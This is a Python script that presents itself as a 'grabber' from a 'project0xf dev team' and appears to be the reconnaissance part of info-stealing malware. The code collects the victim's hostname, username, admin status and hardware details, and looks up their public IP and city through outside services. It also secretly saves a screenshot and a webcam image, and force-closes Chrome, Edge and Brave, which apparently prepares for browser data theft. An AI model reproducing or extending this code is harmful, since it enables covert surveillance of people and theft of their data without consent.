#Note: Do not change any of this code or the grabber will not work. This grabber is brought to u by the project0xf dev team.

import os
import platform
import socket
import subprocess
import time
import psutil
import pyautogui
import io
from PIL import Image
import requests
import datetime
import ctypes
import sys

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

def get_ip():
    try:
        return requests.get('https://api.ipify.org', timeout=5).text
    except:
        return "Unknown"

def get_location():
    try:
        ip = get_ip()
        r = requests.get(f'http://ip-api.com/json/{ip}', timeout=5)
        data = r.json()
        return f"{data.get('city', 'Unknown')}, {data.get('country', 'Unknown')}"
    except:
        return "Unknown"

def get_system_info():
    try:
        hostname = platform.node()
        os_info = f"{platform.system()} {platform.release()}"
        cpu = f"{psutil.cpu_count()} cores ({psutil.cpu_percent(interval=1)}%)"
        ram_total = psutil.virtual_memory().total / (1024**3)
        ram_percent = psutil.virtual_memory().percent
        disk_free = psutil.disk_usage('/').free / (1024**3)
        user = os.getlogin()
        
        return {
            'hostname': hostname,
            'os': os_info,
            'cpu': cpu,
            'ram': f"{ram_total:.1f} GB ({ram_percent}%)",
            'disk': f"{disk_free:.1f} GB free",
            'ip': get_ip(),
            'location': get_location(),
            'user': user,
            'admin': 'Yes' if is_admin() else 'No'
        }
    except:
        return {
            'hostname': 'Unknown',
            'os': 'Unknown',
            'cpu': 'Unknown',
            'ram': 'Unknown',
            'disk': 'Unknown',
            'ip': get_ip(),
            'location': get_location(),
            'user': 'Unknown',
            'admin': 'No'
        }

def take_screenshot():
    try:
        screenshot = pyautogui.screenshot()
        path = os.environ['TEMP'] + '\\screenshot.png'
        screenshot.save(path)
        return path
    except:
        return None

def capture_webcam():
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        if ret:
            path = os.environ['TEMP'] + '\\webcam.png'
            cv2.imwrite(path, frame)
            cap.release()
            return path
        cap.release()
        return None
    except:
        return None

def close_browsers():
    try:
        os.system('taskkill /f /im chrome.exe >nul 2>&1')
        os.system('taskkill /f /im msedge.exe >nul 2>&1')
        os.system('taskkill /f /im brave.exe >nul 2>&1')
        time.sleep(2)
        return True
    except:
        return False

print(get_system_info())

take_screenshot()